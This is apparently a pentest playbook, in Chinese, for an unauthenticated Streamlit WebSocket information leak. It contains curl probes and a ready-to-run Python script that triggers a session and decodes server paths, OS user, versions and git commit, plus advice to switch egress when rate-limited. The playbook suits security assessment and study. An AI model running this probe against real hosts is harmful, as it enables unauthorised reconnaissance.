# Streamlit `/_stcore/stream` 零凭据 WS 会话取证

## 指纹（零凭据，2 发即确认）
| 探测 | 期望 |
|---|---|
| `GET /` | 200，`content-length` 约 1.5KB，`<title>Streamlit</title>`，引用 `/static/js/index.<hash>.js` |
| `GET /_stcore/host-config` | 200 JSON，含 `allowedOrigins` / `useExternalAuthToken` / `blockErrorDialogs` |
| `GET /_stcore/stream` + Upgrade 头 | `HTTP/1.1 101 Switching Protocols`，`Sec-Websocket-Protocol: streamlit` |

> **`useExternalAuthToken: false` 不等于「可越权」**——它只说明该部署没接外部鉴权插件；本条的价值是服务端会把运行环境指纹与脚本绝对路径下发给匿名会话。

## 前置条件
- 无需账号 / Cookie / Token
- 443 可达（Cloudflare 等 CDN 前置**不拦** WS 升级，直接打默认路径即可）
- 客户端能发 raw TLS + 自组 WS 帧（标准库即可，不需要第三方 ws 库）

## 三条踩坑纠正（照这个走，别走弯路）
1. **`python websocket-client` 直连会抛 `WebSocketException("Invalid WebSocket Header")`**：它把 `Origin` 头写了两遍，且对 101 响应解析挑剔。→ 要么先用 `curl --http1.1` 验证 101，要么改用下面这段 raw TLS+socket 自己收发帧。
2. **先用 curl 验 101 最省事**（curl 8.x 支持）：必须 `--http1.1`，默认 HTTP/2 会让 Upgrade 失效。
3. **服务端在你发第一条 BackMsg 之前完全不主动下发**，`recv` 会一直超时——这不是被 WAF 拦。而 `BackMsg` 里 `rerunScript` 的字段号是 **11**（tag `0x5a`），不是 5（field 5 是 `clearCache`）。发 2 字节 `5a 00`（rerunScript = 空 ClientState）就等价于浏览器首次加载页面。

```bash
# 最省事的 101 验证
HOST='<target-host>'
SID=$(python3 -c 'import uuid;print(uuid.uuid4().hex)')
curl -sk --http1.1 --noproxy '*' \
  -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H "Sec-WebSocket-Protocol: streamlit, $SID" \
  -H "Origin: https://$HOST" -D - \
  "https://$HOST/_stcore/stream" -o /dev/null
# 期望首行：HTTP/1.1 101 Switching Protocols
# 返回 400/426 => 不是 Streamlit，或子协议拼错（必须是 "streamlit, <uuid>" 两段）
```

## 完整取证脚本（仅标准库，改 HOST 即用）
```python
import os, ssl, uuid, socket, struct, base64, time

HOST = "<target-host>"
UA   = os.environ.get("ARTEX_UA", "Mozilla/5.0")
sid  = uuid.uuid4().hex

ctx  = ssl._create_unverified_context()
sock = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=20), server_hostname=HOST)
key  = base64.b64encode(os.urandom(16)).decode()
req  = (f"GET /_stcore/stream HTTP/1.1\r\nHost: {HOST}\r\n"
        f"Upgrade: websocket\r\nConnection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
        f"Sec-WebSocket-Protocol: streamlit, {sid}\r\n"
        f"Origin: https://{HOST}\r\nUser-Agent: {UA}\r\n\r\n")
sock.sendall(req.encode())

buf = b""
while b"\r\n\r\n" not in buf:
    c = sock.recv(4096)
    if not c:
        break
    buf += c
assert b"101" in buf.split(b"\r\n")[0], "handshake failed - not streamlit or subprotocol wrong"
print("[handshake]", buf.split(b"\r\n")[0].decode())

def rd(sock, n):
    d = b""
    while len(d) < n:
        c = sock.recv(n - len(d))
        if not c:
            raise ConnectionError("closed")
        d += c
    return d

def recv_frame(sock, timeout=10):
    sock.settimeout(timeout)
    h = rd(sock, 2)
    b1, b2 = h[0], h[1]
    op = b1 & 0xF
    ln = b2 & 0x7F
    if ln == 126:
        ln = struct.unpack(">H", rd(sock, 2))[0]
    elif ln == 127:
        ln = struct.unpack(">Q", rd(sock, 8))[0]
    return op, (rd(sock, ln) if ln else b"")

def send_frame(sock, op, payload):
    mask = os.urandom(4)
    p = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    ln = len(p)
    h = bytearray([0x80 | op])
    if ln < 126:
        h.append(0x80 | ln)
    elif ln < 65536:
        h.append(0x80 | 126); h += struct.pack(">H", ln)
    else:
        h.append(0x80 | 127); h += struct.pack(">Q", ln)
    sock.sendall(bytes(h) + mask + p)

# ---- 关键：BackMsg.rerunScript = field 11 => tag 0x5a，空 ClientState 即 0x00 ----
send_frame(sock, 0x2, b"\x5a\x00")
print("[sent] BackMsg rerun_script (empty ClientState, 2 bytes): 5a00")

frames = []
t0 = time.time()
while len(frames) < 30 and time.time() - t0 < 20:
    try:
        op, data = recv_frame(sock, timeout=max(1.0, 20 - (time.time() - t0)))
    except Exception:
        break
    frames.append(data)
print("[summary] total=%d sizes=%s" % (len(frames), [len(d) for d in frames]))

# ---- 通用 protobuf wire 解码（不依赖 .proto，直接吐可读字段）----
def rv(b, i):
    sh = 0; v = 0
    while i < len(b):
        c = b[i]; i += 1
        v |= (c & 0x7F) << sh
        if not (c & 0x80):
            return v, i
        sh += 7
    raise ValueError

def dec(b, depth=0, maxd=10):
    out = []; i = 0
    while i < len(b):
        try:
            k, i = rv(b, i)
        except Exception:
            return out
        f, w = k >> 3, k & 7
        if w == 0:
            v, i = rv(b, i); out.append("  " * depth + f"f{f} = {v}")
        elif w == 1:
            out.append("  " * depth + f"f{f} i64"); i += 8
        elif w == 5:
            out.append("  " * depth + f"f{f} i32"); i += 4
        elif w == 2:
            ln, i = rv(b, i); ch = b[i:i + ln]; i += ln
            try:
                t = ch.decode("utf-8")
                ok = all(ord(c) >= 0x20 or c in "\t\n\r" for c in t)
            except Exception:
                ok = False; t = ""
            if len(ch) and ok:
                out.append("  " * depth + f"f{f} = {t!r}")
            elif depth < maxd:
                out.append("  " * depth + f"f{f} msg[{ln}]:")
                out += dec(ch, depth + 1, maxd)
    return out

for n, d in enumerate(frames, 1):
    print("=== ForwardMsg #%d (%dB) ===" % (n, len(d)))
    print("\n".join(dec(d)))
```

## 读什么（判据）
- **ForwardMsg#1 的 `newSession`**：`streamlit_version` / `python_version` / `running_os` / `scriptPath`（= 服务器绝对路径 + OS 用户名）/ `git_commit`（可反查上游分支与部署批次）/ `session_id`
  - 解码形态示例：`f4 str='/home/<os-user>/<project>/<sub>/app.py'`、`f3.f1 str='1.53.1'`、`f3.f2 str='3.12.3.final.0'`、`f3.f3 str='linux'`、`f9 str='<40位 git sha>'`
- **后续 delta**：完整 widget 树——标题、radio/selectbox 的 options 与 help 文案、spinner 文案、warning/info/error 文本（常直接暴露业务语义；本例 msg#10 = `f30.f1 str='未找到项目'`，说明无存量业务数据外泄，故按 low 处置）
- 建议把全部 ForwardMsg 落盘（如 `frames_raw.bin`）后再做字符串提取兜底，比只读解码头更不容易漏字段。

## 常见失败原因 / 排查
- **curl 得 400 / 426**：`--http1.1` 没加（HTTP/2 下 Upgrade 被丢弃）；或 `Sec-WebSocket-Protocol` 没写成 `streamlit, <uuid>` 两段。
- **101 成功但零帧、recv 超时**：BackMsg 没发或字段号错（务必 `0x5a 0x00`）；服务端不会主动推送。
- **403 / CF 1020 / challenge**：出口被风控；换出口。CDN 前置本身不拦 WS。
- **`python websocket-client` 报 `Invalid WebSocket Header`**：换 raw socket 实现（见上），别在这上面耗时间。
- **首页不是 Streamlit**：`/static/js/index.*.js` 不存在或 title 不符 → 不是本组件，收手。
- **能拿到 ForwardMsg 但没有 scriptPath**：版本差异（老版本字段位不同），改用全量字符串提取 `strings frames_raw.bin | grep -E '^/|\.py$'` 兜底。

## 边界与影响
- 泄露内容：服务器绝对部署路径、OS 用户名、Streamlit/Python 版本、`running_os`、git commit —— 可直接用于定位源码位置、匹配上游版本已知漏洞、推断部署用户与目录布局。
- 若 widget 树里含业务数据（订单/客户/配置），同一通道可零凭据读取，危害随之升级；本例仅 `未找到项目`。
- 复现红线：只发 1 条 rerunScript（等价浏览器首次加载），不调用任何业务交互控件（按钮/表单提交），不触发 LLM 计费或数据外发；串行只做一次。